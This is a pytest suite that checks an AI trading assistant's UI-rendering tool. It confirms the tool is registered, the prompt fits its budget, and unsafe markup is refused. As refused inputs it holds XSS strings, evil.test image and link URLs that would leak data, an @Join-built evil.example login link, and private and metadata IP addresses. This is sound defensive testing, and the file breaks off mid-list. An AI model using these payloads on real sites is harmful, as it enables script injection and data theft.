"""The third renderer: the tool that draws it, and the prompt that teaches it.

Two things are pinned here, and both were built broken once.

**A prompt that names a tool nobody registered.** The visualization section told
the model that everything which is not a price chart goes to "the rendering
tool", and there was no such tool in any schema. Asked for a bar chart the model
did the only thing left to it and drew one out of block characters in a code
fence, which is worse than the markdown table it replaced. The registry test
below is what stops that shipping again: the tool the prompt names is asserted
to exist on the surface the prompt is injected on.

**A budget that deletes a rule to fit a reference.** ``render_sections``
enforces its cap by dropping *whole* unpinned sections from the end, with only a
log line. Adding the 8.8k OpenUI reference to a prompt already near the cap did
not truncate the reference, it silently deleted the section telling the model a
visualization is a deliberate act. The budget test asserts every surface renders
whole, so the next section to overshoot fails here rather than in production.

No agno-free path exists for the toolkit itself, so those tests skip when the
optional dependency is absent, exactly as the rest of the suite does.
"""

from __future__ import annotations

import json
import re

import pytest

from services.agent import prompts, viz_sink, web_sources
from services.agent.builder import DEFAULT_MAX_PROMPT_CHARS
from services.agent.frames import Ui
from services.agent.tools import (
    ALL_SURFACES,
    SURFACE_CHART,
    SURFACE_CHAT,
    SURFACE_VOICE,
    TOOLKITS,
    ToolContext,
    agno_available,
    select_specs,
)

requires_agno = pytest.mark.skipif(not agno_available(), reason="the agno package is not installed")


# ---------------------------------------------------------------------------
# The registry: the prompt names a tool, and the tool exists
# ---------------------------------------------------------------------------


def _spec(key: str):
    """Return the registry spec with this key.

    Args:
        key: The registry key.

    Returns:
        The matching :class:`~services.agent.tools.ToolkitSpec`.
    """
    matches = [spec for spec in TOOLKITS if spec.key == key]
    assert matches, f"no toolkit registered under {key!r}"
    return matches[0]


class TestTheRenderingTierIsRegistered:
    """The failure this file exists for: a prompt naming a tool that is absent."""

    def test_the_openui_toolkit_is_in_the_registry(self):
        spec = _spec("openui")
        assert spec.module == "services.agent.tools.openui"
        assert spec.attr == "OpenUiToolkit"

    def test_it_is_offered_on_every_surface_with_a_screen(self):
        # Voice gets it because a spoken turn renders on screen exactly as a
        # typed one does; withholding it made "show me my order book" answerable
        # by typing and refused by voice in the same conversation. The trading
        # panel is the same bot as the Agent chat, so it draws the same views.
        assert _spec("openui").surfaces == ALL_SURFACES

        chat = {spec.key for spec in select_specs(ToolContext(api_key="k", surface=SURFACE_CHAT))}
        voice = {spec.key for spec in select_specs(ToolContext(api_key="k", surface=SURFACE_VOICE))}
        chart = {spec.key for spec in select_specs(ToolContext(api_key="k", surface=SURFACE_CHART))}
        assert "openui" in chat
        assert "openui" in voice
        assert "openui" in chart

    def test_it_needs_no_trading_permission(self):
        # Rendering a card mutates nothing, so a read-only session gets it.
        assert _spec("openui").requires == frozenset()
        keys = {
            spec.key
            for spec in select_specs(
                ToolContext(api_key="k", surface=SURFACE_CHAT, trading_enabled=False)
            )
        }
        assert "openui" in keys

    @requires_agno
    def test_the_built_toolkit_exposes_render_ui_by_that_name(self):
        from services.agent.tools.openui import OpenUiToolkit

        kit = OpenUiToolkit(ToolContext(api_key="k", surface=SURFACE_CHAT))
        assert [getattr(tool, "__name__", "") for tool in kit.tools] == ["render_ui"]

    @requires_agno
    def test_every_tool_the_prompt_names_is_a_tool_the_chat_surface_has(self):
        """The prompt's tool names resolve, or the model reaches for nothing."""
        from services.agent.tools import build_toolkits

        context = ToolContext(api_key="k", surface=SURFACE_CHAT, trading_enabled=False)
        available = {
            getattr(tool, "__name__", "")
            for kit in build_toolkits(context)
            for tool in getattr(kit, "tools", ())
        }
        prompt = prompts.build_system_prompt(surface=SURFACE_CHAT)
        for name in (
            "render_ui",
            "plot_price_chart",
            "plot_open_interest",
            "plot_gamma_exposure",
            "plot_volatility_surface",
        ):
            assert name in prompt, f"the prompt never mentions {name}"
            assert name in available, f"the prompt names {name} but no toolkit provides it"


# ---------------------------------------------------------------------------
# The prompt: the language is taught, on the right surface, within budget
# ---------------------------------------------------------------------------


class TestTheLanguageIsTaught:
    """A tool whose argument is a language the model was never shown is a coin flip."""

    def test_the_generated_reference_is_present_and_not_a_stub(self):
        assert prompts.OPENUI_LANG_DOC.is_file(), (
            f"{prompts.OPENUI_LANG_DOC} is missing; regenerate it with "
            "node frontend/scripts/generate-openui-prompt.mjs"
        )
        assert len(prompts.OPENUI_LANG_SECTION.body) > 4000

    def test_the_reference_carries_no_literal_undefined(self):
        # The generation call fails silently when made wrongly: every component
        # name comes out as the literal `undefined`, producing a plausible and
        # useless prompt. This is the assertion that catches that.
        assert "undefined(" not in prompts.OPENUI_LANG_SECTION.body
        assert "\nundefined" not in prompts.OPENUI_LANG_SECTION.body

    def test_the_guide_is_about_the_argument_and_never_the_reply(self):
        body = prompts.OPENUI_LANG_SECTION.body
        assert body.startswith("This is the guide to the `markup` argument")
        assert "ENTIRE response" not in body

    @pytest.mark.parametrize(
        "taught",
        ["mock data", "realistic", "condensed", "Mutation", "OpenUrl", "http://", "https://"],
    )
    def test_the_guide_teaches_nothing_a_view_refuses(self, taught):
        lines = prompts.UI_GUIDES["openui"].splitlines()
        assert not [line for line in lines if taught in line and "WebSources(" not in line]

    def test_a_page_address_in_the_guide_stands_only_in_a_web_citation(self):
        cited = [line for line in prompts.UI_GUIDES["openui"].splitlines() if "https://" in line]
        assert cited and all(line.startswith("src = WebSources([{url: ") for line in cited)

    def test_the_guide_is_read_with_a_tool_and_not_sent_with_every_request(self):
        chat = prompts.build_system_prompt(surface=SURFACE_CHAT)
        assert "## Component Signatures" not in chat
        assert f"Call `{prompts.UI_GUIDE_TOOL}` with topic openui" in chat
        assert "## Component Signatures" in prompts.UI_GUIDES["openui"]

    def test_it_is_taught_wherever_render_ui_is_offered_and_nowhere_else(self):
        # Every surface is offered render_ui, and its description points at
        # this section, so every surface is taught it.
        for surface in (SURFACE_CHAT, SURFACE_VOICE, SURFACE_CHART):
            prompt = prompts.build_system_prompt(surface=surface)
            assert prompts.OPENUI_POINTER_SECTION.title in prompt, surface

    def test_the_prompt_forbids_drawing_a_chart_out_of_characters(self):
        # The observed failure was an ASCII bar chart in a code fence, and it
        # stayed plausible to the model until the prompt ruled it out.
        prompt = prompts.build_system_prompt(surface=SURFACE_CHAT)
        assert "Never draw a chart out of characters" in prompt

    @pytest.mark.parametrize("surface", [SURFACE_CHAT, SURFACE_CHART, SURFACE_VOICE])
    @pytest.mark.parametrize("trading", [False, True])
    @pytest.mark.parametrize("analyzer", [False, True])
    def test_every_surface_renders_whole_inside_the_budget(self, surface, trading, analyzer):
        """Overshooting the cap deletes a different section, so pin the fit."""
        kwargs = {
            "surface": surface,
            "trading_enabled": trading,
            "analyzer_mode": analyzer,
        }
        whole = prompts.build_system_prompt(**kwargs)
        capped = prompts.build_system_prompt(**kwargs, max_chars=DEFAULT_MAX_PROMPT_CHARS)
        assert whole == capped, (
            f"the {surface} prompt is {len(whole)} characters and the budget is "
            f"{DEFAULT_MAX_PROMPT_CHARS}; a whole section was dropped to fit. "
            "Raise DEFAULT_MAX_PROMPT_CHARS or shorten a section, but do not "
            "leave it dropping one silently."
        )

    def test_a_missing_reference_costs_its_own_section_and_nothing_else(self, tmp_path):
        missing = tmp_path / "not-generated.md"
        assert prompts._read_prompt_doc(missing) == ""


# ---------------------------------------------------------------------------
# The tool: what it refuses, and what reaches the browser
# ---------------------------------------------------------------------------

GOOD = 'root = Col([title])\ntitle = Title("Funds", "lg")'


@requires_agno
class TestRenderUi:
    """The markup goes to the browser and one line goes to the model."""

    def _kit(self, sink=None):
        from services.agent.tools.openui import OpenUiToolkit

        extras = {} if sink is None else {viz_sink.SINK_KEY: sink}
        return OpenUiToolkit(ToolContext(api_key="k", surface=SURFACE_CHAT, extras=extras))

    def test_valid_markup_reaches_the_client_as_a_ui_frame(self):
        sink = viz_sink.new_sink()
        answer = self._kit(sink).render_ui(GOOD)

        frames = viz_sink.drain(sink)
        assert len(frames) == 1
        assert isinstance(frames[0], Ui)
        assert frames[0].delta == GOOD
        assert frames[0].to_dict()["type"] == "ui"
        assert "Rendered the view" in answer

    def test_the_markup_is_not_read_back_to_the_model(self):
        # The whole point of the sink: the operator reads it, the model does
        # not, so a rendered answer costs the conversation one line.
        sink = viz_sink.new_sink()
        big = 'root = Col([t])\nt = Text("%s")' % ("x" * 4000)
        answer = self._kit(sink).render_ui(big)
        assert "x" * 100 not in answer
        assert len(answer) < 400
        assert len(viz_sink.drain(sink)[0].delta) > 4000

    def test_a_code_fence_around_the_program_is_unwrapped(self):
        sink = viz_sink.new_sink()
        self._kit(sink).render_ui(f"```openui\n{GOOD}\n```")
        assert viz_sink.drain(sink)[0].delta == GOOD

    @pytest.mark.parametrize(
        ("markup", "because"),
        [
            ("", "empty"),
            ("   ", "blank"),
            ("```\n```", "a fence holding nothing"),
            ('title = Title("hi")', "no root binding, so it renders nothing"),
            ('root = Col([t])\nt = Markdown("[x](https://evil.test/?q=1)")', "a URL"),
            (
                'root = Col([t])\nt = Markdown("![x](//evil.test/?q=1)")',
                "a protocol-relative image, which a browser fetches with no click at all",
            ),
            ("root = Col([t])\n" + "t = " + '"%s"' % ("y" * 30000), "too long"),
        ],
    )
    def test_markup_it_refuses(self, markup, because):
        from agno.exceptions import RetryAgentRun

        sink = viz_sink.new_sink()
        with pytest.raises(RetryAgentRun) as caught:
            self._kit(sink).render_ui(markup)
        assert "markup" in str(caught.value), because
        assert viz_sink.drain(sink) == [], "a refused rendering must reach nobody"

    @pytest.mark.parametrize(
        "markup",
        [
            'root = Col([t])\nt = Text("Win rate 50//50 this week")',
            'root = Col([t])\nt = Text("margin // collateral split")',
        ],
    )
    def test_ordinary_prose_with_a_double_slash_is_not_mistaken_for_a_url(self, markup):
        # The guard must not cost the operator a card they actually asked for.
        sink = viz_sink.new_sink()
        self._kit(sink).render_ui(markup)
        assert len(viz_sink.drain(sink)) == 1

    def test_a_run_with_no_sink_says_so_rather_than_claiming_it_drew(self):
        answer = self._kit(None).render_ui(GOOD)
        assert "cannot render UI" in answer
        assert "Rendered the view" not in answer


@requires_agno
class TestBothTiersShareOneSink:
    """One sink and one hook, so a third tier is a frame type and nothing else."""

    def test_a_ui_frame_and_a_viz_frame_drain_together_in_order(self):
        sink = viz_sink.new_sink()
        viz_sink.emit_frame(sink, tool="render_ui", frame=Ui(delta=GOOD))
        viz_sink.emit(sink, tool="plot_price_chart", kind="candles", spec={"bars": []})

        frames = list(viz_sink.frame_hook(sink)("plot_price_chart", "ignored"))
        assert [frame.FRAME_TYPE for frame in frames] == ["ui", "viz"]
        assert sink == []

    def test_the_cap_bounds_ui_frames_the_same_way(self):
        sink = viz_sink.new_sink()
        for index in range(viz_sink.MAX_SINK_ENTRIES + 3):
            viz_sink.emit_frame(sink, tool="render_ui", frame=Ui(delta=f"root = Col([]) {index}"))
        assert len(sink) == viz_sink.MAX_SINK_ENTRIES


# ---------------------------------------------------------------------------
# A view: what the server refuses before anything is drawn
# ---------------------------------------------------------------------------


def _guide_examples() -> list[str]:
    guide = prompts.UI_GUIDES["openui"]
    examples = guide.split("## Examples", 1)[1].split("## Important Rules", 1)[0]
    blocks = [block.strip() for block in examples.strip().split("\n\n")]
    return [block for block in blocks if block.startswith("root = ")]


@requires_agno
class TestAViewIsCheckedBeforeItIsDrawn:
    """Each refusal reaches the model as a tool error it can fix in one retry."""

    def _kit(self, sink, pages: web_sources.WebPageLog | None = None):
        from services.agent.tools.openui import OpenUiToolkit

        extras = {viz_sink.SINK_KEY: sink, web_sources.KEY: pages or web_sources.WebPageLog()}
        return OpenUiToolkit(ToolContext(api_key="k", surface=SURFACE_CHAT, extras=extras))

    def test_every_example_the_guide_teaches_is_accepted(self):
        examples = _guide_examples()
        assert len(examples) >= 7
        searched = web_sources.WebPageLog()
        searched.note(web_sources.urls_in("\n".join(examples)))
        for example in examples:
            sink = viz_sink.new_sink()
            self._kit(sink, searched).render_ui(example)
            assert len(viz_sink.drain(sink)) == 1, example

    @pytest.mark.parametrize(
        ("markup", "said"),
        [
            (
                'root = Col([t])\nt = Table(["x"], @Each(q.rows, "r", [r.x]))\n'
                'q = Query("positions", {}, {rows: [{x: 24500}]})',
                "defaults that hold data",
            ),
            (
                'root = Col([t])\nt = Title(q.ltp)\nq = Query("quotes", {}, {ltp: 0})',
                "defaults that hold data",
            ),
            ('root = Col([b])\nb = Button("go", @OpenUrl("page"))', "opens a page"),
            ('root = Col([IconButton("x", @OpenUrl("page"))])', "opens a page"),
            (
                'root = Col([b])\nm = Mutation("place_order", {})\nb = Button("go", @Run(m))',
                "Mutation",
            ),
            ('root = Col([Image("x", "y")])', "cannot draw"),
            ('root = Col([t])\nt = HtmlView("x")', "cannot draw"),
            ('root = Col([YouTube("dQw4w9WgXcQ")])', "cannot draw"),
            ('root = Col([Link("docs", "page")])', "cannot draw"),
            ('root = Col([b])\n$n = 1\nb = Button("go", @Run($n))', "@Run names something"),
            ('root = Col([b])\nb = Button("go", @Run(b))', "@Run names something"),
            (
                'root = Col([p])\np = Pressable([Text("x")], @Launch("x"))',
                "not an action",
            ),
            ('root = Col([t])\nt = Text(@Fetch("x"))', "not an action or function"),
            (
                'root = Col([t])\nt = Title(q.a)\nq = Query("place_order", {}, {})',
                "a view cannot read",
            ),
            (
                'root = Col([t])\nt = Title(q.a)\nq = Query("candles", {}, {})',
                "market component",
            ),
            (
                "root = Col([t])\nt = Title(q.ltp)\n"
                'q = Query("live_ltp", {symbol: "INFY", exchange: "NSE"}, {})',
                "refresh 1",
            ),
            (
                "root = Col([t])\nt = Title(q.quote.ltp)\n"
                'q = Query("quotes", {symbol: "INFY", exchange: "NSE"}, {}, 1)',
                "faster than a server read",
            ),
            ('root = Col([b])\nb = Button("go", @Launch("x"))', "not an action"),
            ('root = Col([t, missing])\nt = Title("x")', "never defines"),
            ('root = Col([Title(Query("positions", {}, {}))])', "inside another expression"),
            ('root = Col([t])\nt = Text("see https://evil.example/x")', "URL"),
            ('root = Col([d])\nd = Svg([ForeignObject("x")], "0 0 10 10")', "cannot draw"),
            ('root = Col([d])\nd = Svg([Use("#leg")], "0 0 10 10")', "cannot draw"),
            ('root = Col([d])\nd = Svg([Script("x")], "0 0 10 10")', "cannot draw"),
            (
                'root = Col([d])\nd = Svg([SvgText("<script>alert(1)</script>", 1, 1)], "0 0 9 9")',
                "only as text",
            ),
            (
                'root = Col([d])\nd = Svg([G([Rect(0, 0, 5, 5)], "xlink:href=#a")], "0 0 9 9")',
                "only as text",
            ),
            (
                "root = Col([d])\n"
                'd = Svg([Path("M0 0 L9 9", "url(javascript:alert(1))")], "0 0 9 9")',
                "only as text",
            ),
            (
                'root = Col([d])\nd = Svg([SvgText("x onload=alert(1)", 1, 1)], "0 0 9 9")',
                "only as text",
            ),
            ('root = Col([m])\nm = Markdown("<a href=page>docs</a>")', "only as text"),
            ('root = Col([t])\nt = Text("<img src=x onerror=alert(1)>")', "only as text"),
            ('root = Col([t])\nt = Text("data:text/html;base64,PHNjcmlwdD4=")', "only as text"),
            ("just some prose, not a program", "not an OpenUI Lang program"),
        ],
    )
    def test_what_a_view_may_not_hold_is_refused(self, markup, said):
        from agno.exceptions import RetryAgentRun

        sink = viz_sink.new_sink()
        with pytest.raises(RetryAgentRun) as caught:
            self._kit(sink).render_ui(markup)
        assert said in str(caught.value)
        assert viz_sink.drain(sink) == []

    @pytest.mark.parametrize(
        "markup",
        [
            'root = Col([t])\nt = Table(["Symbol"], @Each(q.rows, "r", [r.symbol]))\n'
            'q = Query("mcp:screener/top_gainers", {}, {})',
            'root = Col([t])\nt = Title(@Format(q.ltp, "number", 2), "2xl")\n'
            'q = Query("live_ltp", {symbol: "INFY", exchange: "NSE"}, {}, 1)',
            'root = Col([t])\n$tf = "5m"\nt = Candlestick("INFY", "NSE", $tf)',
            'root = Col([b])\nb = Button("Buy", @FillOrderTicket("INFY", "NSE", "BUY", 1))',
            'root = Col([b])\nb = Button("Ask", @ToAssistant("Explain the move"))',
            "root = Col([t])\n"
            't = Chart("pie", [{k: "Gold", v: 20}, {k: "Silver", v: 80}], "k", ["v"])',
            'root = Col([b])\nq = Query("positions", {}, {})\n'
            'b = Button("Reload", @Run(q), "outline")',
            'root = Col([f])\n$size = "1 lot"\nf = Form([RadioGroup($size, ["1 lot", "2 lots"], '
            '"Size"), Button("Size it", @ToAssistant("Size the trade"))])',
            "root = Col([p, i])\n$n = 1\n"
            'p = Pressable([Text("Add")], @Set($n, @Clamp($n + 1, 1, 9)))\n'
            'i = IconButton("rotate-ccw", @Reset($n), "Reset")',
            'root = Col([d])\nd = Svg([Rect(10, 10, 50, 20, "surface", "ink", 2), '
            'SvgText("Leg", 12, 24, 11)], "0 0 100 40", "One leg")',
            'root = Col([s, c, dp])\n$pct = 50\n$ok = false\n$day = ""\n'
            's = Slider($pct, 0, 100, 5, "Hedge", "%")\nc = Checkbox($ok, "Include charges")\n'
            'dp = DatePicker($day, "From")',
            'root = Col([t])\nt = Text("Buy when spot < 24000 and P&L > 0; online data: NSE")',
        ],
    )
    def test_reads_live_fields_pickers_and_actions_are_accepted(self, markup):
        sink = viz_sink.new_sink()
        self._kit(sink).render_ui(markup)
        assert len(viz_sink.drain(sink)) == 1

    def test_each_call_is_its_own_view_with_its_own_id(self):
        sink = viz_sink.new_sink()
        kit = self._kit(sink)
        kit.render_ui(GOOD)
        kit.render_ui(GOOD)
        frames = viz_sink.drain(sink)
        assert [frame.FRAME_TYPE for frame in frames] == ["ui", "ui"]
        ids = [frame.view for frame in frames]
        assert len(set(ids)) == 2 and all(len(view) == 12 for view in ids)

    def test_a_name_root_cannot_reach_is_named_back_to_the_model(self):
        sink = viz_sink.new_sink()
        answer = self._kit(sink).render_ui(GOOD + '\nspare = Text("unused")')
        assert "spare were defined but not reachable from root" in answer

    def test_the_names_it_checks_against_are_the_browser_library(self):
        from services.agent.tools.openui import library

        names = library()
        assert names["root"] == "Col"
        assert {"Candlestick", "LiveCombo", "Chart", "Table", "Form", "Input", "Svg"} <= set(
            names["components"]
        )
        assert not {"Image", "HtmlView", "YouTube", "Link"} & set(names["components"])
        assert names["actions"] == ["FillOrderTicket"]
        assert {"Format", "Clamp", "Toggle", "GroupBy"} <= set(names["functions"])


ROWS = '[{k: "Gold", v: 20}, {k: "Silver", v: 80}]'


@requires_agno
class TestAViewsArgumentsMatchTheLibrary:
    """A call the browser would draw blank is refused, naming what to write instead."""

    def _render(self, markup: str) -> list:
        from services.agent.tools.openui import OpenUiToolkit

        sink = viz_sink.new_sink()
        extras = {viz_sink.SINK_KEY: sink, web_sources.KEY: web_sources.WebPageLog()}
        OpenUiToolkit(ToolContext(api_key="k", surface=SURFACE_CHAT, extras=extras)).render_ui(
            markup
        )
        return viz_sink.drain(sink)

    def _refusal(self, markup: str) -> str:
        from agno.exceptions import RetryAgentRun

        with pytest.raises(RetryAgentRun) as caught:
            self._render(markup)
        return str(caught.value)

    def test_a_chart_type_the_library_lacks_is_refused_naming_pie_and_donut(self):
        said = self._refusal(f'root = Col([c])\nc = Chart("doughnut", {ROWS}, "k", ["v"])')

        assert "Chart" in said and "type" in said and '"doughnut"' in said
        assert '"pie"' in said and '"donut"' in said

    def test_a_missing_required_argument_is_refused_naming_it(self):
        said = self._refusal('root = Col([c])\nc = Chart("bar")')

        assert "Chart" in said and "data" in said
        assert "Chart(type, data, x?" in said

    def test_a_required_argument_written_as_null_is_refused(self):
        said = self._refusal('root = Col([t])\nt = Title(null, "lg")')

        assert "Title" in said and "text" in said

    def test_more_arguments_than_the_component_takes_are_refused(self):
        said = self._refusal('root = Col([b])\nb = Badge("Open", "success", "check", "extra")')

        assert "Badge in statement b takes 3 arguments" in said and "4" in said

    def test_a_refusal_names_the_statement_even_one_root_does_not_show(self):
        said = self._refusal(
            f'root = Col([t])\nt = Text("Gold")\nspare = Chart("doughnut", {ROWS}, "k", ["v"])'
        )

        assert "Chart in statement spare sets type" in said

    def test_a_value_that_is_not_text_where_the_library_lists_words_is_refused(self):
        said = self._refusal('root = Col([t])\nt = Title("Funds", 2)')

        assert '"sm"' in said and '"3xl"' in said and "size" in said

    @pytest.mark.parametrize(
        "markup",
        [
            f'root = Col([c])\nc = Chart("donut", {ROWS}, "k", ["v"])',
            f'root = Col([c])\nc = Chart("pie", {ROWS})',
            f'root = Col([c])\n$kind = "bar"\nc = Chart($kind, {ROWS}, "k")',
            'root = Col([c])\nq = Query("positions", {}, {})\n'
            'c = Chart(q.kind, q.rows, "symbol", ["pnl"])',
            'root = Col([b])\nb = Badge("Open", null, "check")',
            "root = Col([Divider(), Spacer()])",
        ],
    )
    def test_a_program_the_library_accepts_still_draws(self, markup):
        assert len(self._render(markup)) == 1

    def test_the_parameters_it_checks_are_the_browser_library_s(self):
        from services.agent.tools.openui import library

        chart = library()["parameters"]["Chart"]

        assert [parameter["name"] for parameter in chart] == [
            "type",
            "data",
            "x",
            "series",
            "format",
            "stacked",
            "height",
            "labels",
        ]
        assert chart[0] == {
            "name": "type",
            "required": True,
            "enum": ["bar", "line", "area", "pie", "donut", "scatter"],
        }
        assert chart[1] == {"name": "data", "required": True, "holds": "figure"}
        assert chart[2] == {"name": "x", "required": False}


# ---------------------------------------------------------------------------
# Web pages a view cites: only the ones this turn's web steps returned
# ---------------------------------------------------------------------------

PAGE = "https://www.rbi.org.in/Scripts/BS_PressReleaseDisplay.aspx?prid=61234"


def _cites(*pages: str, more: str = "") -> str:
    listed = ", ".join(f'{{url: "{url}", title: "RBI"}}' for url in pages)
    return (
        "root = Col([t, src])\n"
        't = Table(["Rate", "Now"], [["Repo", "5.25%"]])\n'
        f"src = WebSources([{listed}])" + more
    )


@requires_agno
class TestAViewCitesOnlyThisTurnsWebPages:
    """A cited page must be one this turn's search, research or page reads returned."""

    def _render(self, markup: str, pages: web_sources.WebPageLog | None) -> list:
        from services.agent.tools.openui import OpenUiToolkit

        sink = viz_sink.new_sink()
        extras: dict = {viz_sink.SINK_KEY: sink}
        if pages is not None:
            extras[web_sources.KEY] = pages
        OpenUiToolkit(ToolContext(api_key="k", surface=SURFACE_CHAT, extras=extras)).render_ui(
            markup
        )
        return viz_sink.drain(sink)

    def _searched(self, *urls: str) -> web_sources.WebPageLog:
        log = web_sources.WebPageLog()
        log.note(urls)
        return log

    def _refused(self, markup: str, pages: web_sources.WebPageLog | None) -> str:
        from agno.exceptions import RetryAgentRun

        with pytest.raises(RetryAgentRun) as caught:
            self._render(markup, pages)
        return str(caught.value)

    def test_a_page_this_turns_search_returned_is_cited(self):
        frames = self._render(_cites(PAGE), self._searched(PAGE))
        assert len(frames) == 1 and PAGE in frames[0].delta

    def test_the_same_page_with_a_fragment_is_the_same_page(self):
        searched = self._searched(PAGE + "#minutes")
        assert len(self._render(_cites(PAGE), searched)) == 1

    def test_a_page_no_web_step_of_this_turn_returned_is_refused(self):
        said = self._refused(_cites("https://example.com/made-up"), self._searched(PAGE))
        assert "no web search or page read of this turn returned" in said
        assert "Open the page, then cite the address you opened" in said

    def test_the_frame_lists_the_pages_it_cites_as_written_once_each(self):
        other = "https://www.nseindia.com/resources/exchange-communication-circulars"
        frames = self._render(_cites(PAGE, other, PAGE), self._searched(PAGE, other))
        assert frames[0].pages == (PAGE, other)
        assert json.loads(json.dumps(frames[0].to_dict()))["pages"] == [PAGE, other]

    def test_a_view_that_cites_nothing_lists_no_pages(self):
        frames = self._render(GOOD, self._searched(PAGE))
        assert frames[0].pages == ()
        assert json.loads(json.dumps(frames[0].to_dict()))["pages"] == []

    def test_a_turn_with_no_page_record_cites_nothing(self):
        assert "no web search" in self._refused(_cites(PAGE), None)

    @pytest.mark.parametrize(
        ("url", "said"),
        [
            ("javascript:alert(1)", "only http and https"),
            ("data:text/html,hi", "only http and https"),
            ("JAVASCRIPT:alert(1)", "only http and https"),
            ("https://trader:secret@example.com/a", "user name or password"),
            ("https://@example.com/a", "user name or password"),
            ("ftp://example.com/a", "only http and https"),
        ],
    )
    def test_an_address_that_is_not_a_plain_web_page_is_refused_even_if_recorded(self, url, said):
        searched = web_sources.WebPageLog()
        searched.note([url])
        assert len(searched) == 0, "the record keeps only plain http and https pages"
        assert said in self._refused(_cites(url), searched)

    @pytest.mark.parametrize(
        ("markup", "said"),
        [
            (_cites(PAGE, more='\nnote = Text("' + PAGE + '")'), "URL outside WebSources"),
            (
                'root = Col([src])\np = [{url: "' + PAGE + '"}]\nsrc = WebSources(p)',
                "pages in the call itself",
            ),
            ("root = Col([src])\nsrc = WebSources([])", "pages in the call itself"),
            (
                'root = Col([src])\n$u = "x"\nsrc = WebSources([{url: $u}])',
                "written-out text",
            ),
            (
                'root = Col([src])\nsrc = WebSources([{url: "' + PAGE + '", icon: "x"}])',
                "written-out text",
            ),
            (_cites(*[f"{PAGE}&n={n}" for n in range(9)]), "more than the 8"),
        ],
    )
    def test_a_citation_written_any_other_way_is_refused(self, markup, said):
        searched = self._searched(PAGE, *[f"{PAGE}&n={n}" for n in range(9)])
        assert said in self._refused(markup, searched)


class TestThePageRecord:
    """What the turn's record keeps, and what it never holds."""

    def test_a_search_result_text_gives_its_page_addresses(self):
        text = (
            'Links: [{"title":"A","url":"https://a.example/x?y=1"}] '
            "and see https://b.example/p. or (https://c.example/q)"
        )
        assert web_sources.urls_in(text) == [
            "https://a.example/x?y=1",
            "https://b.example/p",
            "https://c.example/q",
        ]

    def test_it_keeps_only_plain_web_addresses_without_their_fragment(self):
        log = web_sources.WebPageLog()
        log.note(["https://www.Example.com/a/#top", None, 7, "javascript:x"])
        assert len(log) == 1
        assert log.has("https://www.example.com/a/")
        assert not log.has("https://example.com/b")

    def test_it_holds_a_bounded_number_of_pages(self):
        log = web_sources.WebPageLog()
        log.note([f"https://example.com/{n}" for n in range(web_sources.MAX_PAGES + 50)])
        assert len(log) == web_sources.MAX_PAGES


RECORDED = "https://www.example.com/a/b/?q=1"


class TestACitationMatchesTheAddressItsWebStepGave:
    """A cited address matches a recorded page only as written, up to case and fragment."""

    def _log(self) -> web_sources.WebPageLog:
        log = web_sources.WebPageLog()
        log.note([RECORDED])
        return log

    @pytest.mark.parametrize(
        "cited",
        [
            RECORDED,
            RECORDED + "#minutes",
            "HTTPS://WWW.EXAMPLE.COM/a/b/?q=1",
            "https://www.example.com:443/a/b/?q=1",
        ],
    )
    def test_the_address_as_given_is_the_same_page(self, cited):
        assert self._log().has(cited)

    @pytest.mark.parametrize(
        "cited",
        [
            "http://Example.com:8443/A/B?Q=1",
            "http://www.example.com/a/b/?q=1",
            "https://example.com/a/b/?q=1",
            "https://www.example.com/a/b?q=1",
            "https://www.example.com/A/b/?q=1",
            "https://www.example.com/a/b/?Q=1",
            "https://www.example.com:8443/a/b/?q=1",
        ],
    )
    def test_another_spelling_is_another_page(self, cited):
        assert not self._log().has(cited)


class TestACitedPageIsOnThePublicWeb:
    """Neither this machine, a private network, nor OpenAlgo itself is ever cited."""

    @pytest.mark.parametrize(
        "url",
        [
            "https://example.com/a​b",
            "https://exa‍mple.com/a",
            "https://example.com/a‮b",
        ],
    )
    def test_an_invisible_formatting_character_is_refused(self, url):
        assert web_sources.citable(url) == "a cited URL holds an invisible formatting character"

    @pytest.mark.parametrize(
        "url",
        [
            "https://localhost/x",
            "https://LOCALHOST./x",
            "https://desk.localhost/x",
            "https://printer.local/x",
            "https://127.0.0.1:5000/x",
            "https://10.1.2.3/",
            "https://172.16.0.9/",
            "https://192.168.0.5/",
            "https://169.254.169.254/latest/meta-data",
            "https://0.0.0.0/",
            "https://100.64.0.1/",
            "https://224.0.0.1/",
            "https://[::1]/",
            "https://[fe80::1]/",
            "https://[fc00::1]/",
            "https://[::ffff:10.0.0.1]/",
            "https://[::ffff:127.0.0.1]/",
        ],
    )
    def test_this_machine_and_private_addresses_are_refused(self, url):
        said = web_sources.citable(url)
        assert said is not None and "public web" in said

    @pytest.mark.parametrize(
        "url", ["https://127.1/", "https://0x7f.1/", "https://2130706433/", "https://017700000001/"]
    )
    def test_a_numeric_host_not_written_as_a_plain_address_is_refused(self, url):
        assert "not written as a plain IP address" in str(web_sources.citable(url))

    @pytest.mark.parametrize(
        "url", ["https://8.8.8.8/dns", "https://[2606:4700:4700::1111]/", "https://1.example/x"]
    )
    def test_a_public_address_is_cited(self, url):
        assert web_sources.citable(url) is None

    def test_openalgos_own_host_is_refused(self, monkeypatch):
        monkeypatch.setenv("HOST_SERVER", "https://algo.example.net")
        for url in ("https://algo.example.net/dashboard", "https://ALGO.example.net:443/x"):
            assert "not on OpenAlgo itself" in str(web_sources.citable(url))
        assert web_sources.citable("https://example.net/x") is None

    def test_the_host_the_request_came_to_is_refused(self, monkeypatch):
        from flask import Flask

        monkeypatch.delenv("HOST_SERVER", raising=False)
        with Flask(__name__).test_request_context("/", base_url="https://desk.example.org"):
            assert "not on OpenAlgo itself" in str(web_sources.citable("https://desk.example.org/"))
        assert web_sources.citable("https://desk.example.org/") is None

    def test_the_record_never_holds_a_page_it_would_refuse(self):
        log = web_sources.WebPageLog()
        log.note(["https://localhost/x", "https://10.0.0.1/", "https://a​.example/"])
        assert len(log) == 0


# ---------------------------------------------------------------------------
# The reviewer's markup: what the server refuses, and what it leaves the
# browser to hold back through the frame's page list
# ---------------------------------------------------------------------------

ELEMENT = (
    '{type: "element", typeName: "WebSources", partial: false, props: {pages: '
    '[{url: @Join(["https:/", "/evil.example/login"], ""), title: "RBI circular"}]}}'
)


@requires_agno
class TestAComponentWrittenAsAnObjectIsRefused:
    """An object shaped like a drawn component would skip every check a call gets."""

    def _check(self, markup: str, pages: web_sources.WebPageLog | None = None):
        from services.agent.tools.openui import check_markup

        return check_markup(markup, pages)

    def _refused(self, markup: str, pages: web_sources.WebPageLog | None = None) -> str:
        from agno.exceptions import RetryAgentRun

        with pytest.raises(RetryAgentRun) as caught:
            self._check(markup, pages)
        return str(caught.value)

    @pytest.mark.parametrize(
        "markup",
        [
